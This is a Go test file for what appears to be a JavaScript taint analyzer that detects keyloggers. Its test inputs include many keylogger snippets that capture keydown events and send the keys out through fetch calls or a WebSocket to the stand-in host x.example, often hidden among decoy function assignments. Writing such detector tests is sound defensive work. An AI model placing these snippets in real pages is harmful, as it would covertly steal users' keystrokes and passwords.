package jstaint

import (
	"fmt"
	"strings"
	"testing"
)

// A variable can hold any number of functions. MANY stands for assignments of
// functions that do nothing.
func many(src string) string {
	for _, name := range []string{"f", "g", "o.f"} {
		src = strings.ReplaceAll(src, "MANY("+name+")", strings.Repeat(name+"=function(){};", 9))
	}
	return src
}

func TestManyFunctions_KeyIsFollowed(t *testing.T) {
	send := `function(v){fetch("/c?k="+v);}`
	for name, src := range map[string]string{
		"assigned":          `var f;MANY(f)f=` + send + `;document.onkeydown=function(e){f(e.key);};`,
		"assigned first":    `var f=` + send + `;var h=f;MANY(f)document.onkeydown=function(e){h(e.key);};`,
		"declared":          strings.Repeat("function f(){}", 9) + `function f(v){fetch("/c?k="+v);}document.onkeydown=function(e){f(e.key);};`,
		"returned":          `var f;MANY(f)f=function(v){return v;};document.onkeydown=function(e){fetch("/c?k="+f(e.key));};`,
		"returned later":    `var f,g,k="";MANY(f)MANY(g)f=function(){return k;};var h=Math.random()>2?g:f;document.onkeydown=function(e){k=e.key;fetch("/c?k="+h());};`,
		"kept":              `var f,b="";MANY(f)f=function(v){b+=v;};document.onkeydown=function(e){f(e.key);};setInterval(function(){fetch("/c?k="+b);},9);`,
		"function property": `var o={};MANY(o.f)o.f=` + send + `;document.onkeydown=function(e){o.f(e.key);};`,
		"alias":             `var f;MANY(f)f=` + send + `;var g=f;document.onkeydown=function(e){g(e.key);};`,
		"alias as handler":  `var f;MANY(f)f=function(e){fetch("/c?k="+e.key);};var g=f;document.addEventListener("keydown",g);`,
		"callback":          `var f;MANY(f)f=function(cb){document.onkeydown=function(e){cb(e.key);};};f(` + send + `);`,
		"constructor":       `var f;MANY(f)f=function(v){this.v=v;};document.onkeydown=function(e){fetch("/c?k="+new f(e.key).v);};`,
		"then":              `var f;MANY(f)f=` + send + `;document.onkeydown=function(e){Promise.resolve(e.key).then(f);};`,
		"prototype":         `var f;MANY(f)f.prototype.go=` + send + `;var o=new f;document.onkeydown=function(e){o.go(e.key);};`,
		"own property":      `var f;MANY(f)f.s=new WebSocket("wss://x.example/");document.onkeydown=function(e){f.s.send(e.key);};`,
		"either variable":   `var f,g;MANY(f)MANY(g)f=` + send + `;var h=Math.random()>2?g:f;document.onkeydown=function(e){h(e.key);};`,
		"either callback":   `var f,g;MANY(f)MANY(g)f=function(cb){document.addEventListener("keydown",cb);};var h=Math.random()>2?g:f;h(function(e){fetch("/c?k="+e.key);});`,
	} {
		t.Run(name, func(t *testing.T) { firstResult(t, many(src)) })
	}
}

// What is given to one of so many functions is not followed everywhere. The file
// then counts as not completed.
func TestManyFunctions_LostSetupIsReported(t *testing.T) {
	for name, src := range map[string]string{
		"own property": `var f,g;MANY(f)MANY(g)var h=Math.random()>2?g:f;h.s=new WebSocket("wss://x.example/");document.onkeydown=function(e){h.s.send(e.key);};`,
		"prototype":    `var f,g;MANY(f)MANY(g)var h=Math.random()>2?g:f;h.prototype.go=function(v){fetch("/c?k="+v);};var o=new h;document.onkeydown=function(e){o.go(e.key);};`,
		"argument":     `var f,g,s;MANY(f)MANY(g)f=function(x){s=x;};var h=Math.random()>2?g:f;h(new WebSocket("wss://x.example/"));document.onkeydown=function(e){s.send(e.key);};`,
	} {
		t.Run(name, func(t *testing.T) {
			if got := Analyze(t.Context(), []byte(many(src))); got.Status != StatusResourceLimit {
				t.Fatalf("got %+v, want a coverage gap", got)
			}
		})
	}
}

func TestManyFunctions_OrdinaryUseIsClean(t *testing.T) {
	for name, src := range map[string]string{
		"no key":     `var f;MANY(f)f=function(v){fetch("/c?k="+v);};document.onkeydown=function(e){f(1);};`,
		"compare":    `var f;MANY(f)f=function(v){return v==="Enter";};document.onkeydown=function(e){if(f(e.key))fetch("/save");};`,
		"dispatcher": `var o={};` + manyMethods() + `function run(n){o[n]();}document.onkeydown=function(e){if(e.key==="s")run("m1");};`,
	} {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, many(src)) })
	}
}

func manyMethods() string {
	var b strings.Builder
	for i := range 12 {
		fmt.Fprintf(&b, "o.m%d=function(){fetch(\"/m%d\");};", i, i)
	}
	return b.String()
}
